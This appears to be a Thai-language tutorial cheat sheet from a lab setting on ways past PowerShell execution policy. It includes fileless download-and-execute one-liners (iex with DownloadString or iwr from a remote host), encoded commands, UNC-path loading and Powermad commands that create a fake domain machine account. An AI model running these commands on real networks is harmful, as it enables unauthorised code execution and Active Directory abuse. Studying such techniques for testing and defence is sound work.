## วิธีที่ 1: Set-ExecutionPolicy (แก้ทั้ง Session)

```powershell
Set-ExecutionPolicy Bypass -Scope Process -Force
. .\script.ps1
```

**เหมาะกับ:** ใช้งานใน session เดียวกัน ไม่แก้ถาวร

---

## วิธีที่ 2: iex + Get-Content (ข้าม Policy ทั้งหมด)

```powershell
iex (Get-Content .\script.ps1 -Raw)
```

**เหมาะกับ:** ไฟล์อยู่บน disk แล้ว ไม่อยากแก้ policy

---

## วิธีที่ 3: iex + DownloadString (ดึงจาก web แล้วรันเลย)

```powershell
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/script.ps1')
```

**เหมาะกับ:** ไฟล์อยู่บน web server ไม่แตะ disk เลย Fileless!

---

## วิธีที่ 4: iex + iwr (ย่อกว่า วิธีที่ 3)

```powershell
iex (iwr http://172.16.100.X/script.ps1 -UseBasicParsing)
```

**เหมาะกับ:** พิมพ์สั้นกว่า ผลเหมือนกันเลย

---

## วิธีที่ 5: -EncodedCommand (encode ทั้ง command)

```powershell
# สร้าง encoded command ก่อน
$cmd = ". .\Powermad.ps1; New-MachineAccount -MachineAccount FAKE01 ..."
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$enc = [Convert]::ToBase64String($bytes)

# รัน
powershell -EncodedCommand $enc
```

**เหมาะกับ:** ใส่ใน Jenkins หรือ script ที่รัน command จากภายนอก

---

## วิธีที่ 6: -Command แบบ inline (ข้าม policy ได้บางส่วน)

```powershell
powershell -ExecutionPolicy Bypass -Command ". .\Powermad.ps1; New-MachineAccount -MachineAccount FAKE01 -Password (ConvertTo-SecureString 'Password123!' -AsPlainText -Force)"
```

**เหมาะกับ:** รัน command เดียวจบ ไม่ต้องเปิด interactive shell

---

## วิธีที่ 7: Dot-source จาก UNC Path (ไม่ต้องโหลดลง disk)

```powershell
. \\172.16.100.X\share\Powermad.ps1
```

**เหมาะกับ:** มี SMB share ตั้งไว้ ไม่ต้องใช้ web server

---

## 📊 สรุปเปรียบเทียบ

|วิธี|แตะ Disk?|ง่ายไหม?|เหมาะกับ|
|---|---|---|---|
|Set-ExecutionPolicy|✅|ง่าย|ใช้ทั่วไป|
|iex + Get-Content|✅|ง่าย|ไฟล์อยู่บน disk|
|iex + DownloadString|❌ Fileless|ง่าย|web server|
|iex + iwr|❌ Fileless|ง่ายสุด|web server|
|EncodedCommand|❌ Fileless|ซับซ้อน|Jenkins/automation|
|-Command inline|✅|กลางๆ|one-liner|
|UNC Path|❌ Fileless|ง่าย|SMB share|

---

## 💡 จุดที่ต้องระวัง

|ประเด็น|คำตอบ|
|---|---|
|`-File` ใช้ได้ไหม?|**ไม่ได้!** load function เข้า session ไม่ได้|
|Dot-source คืออะไร?|`. .\script.ps1` โหลด function เข้า session ปัจจุบัน|
|วิธีไหน Fileless?|DownloadString, iwr, UNC Path, EncodedCommand|
|AMSI ยังทำงานอยู่ไหม?|**ยังอยู่!** bypass execution policy ≠ bypass AMSI|
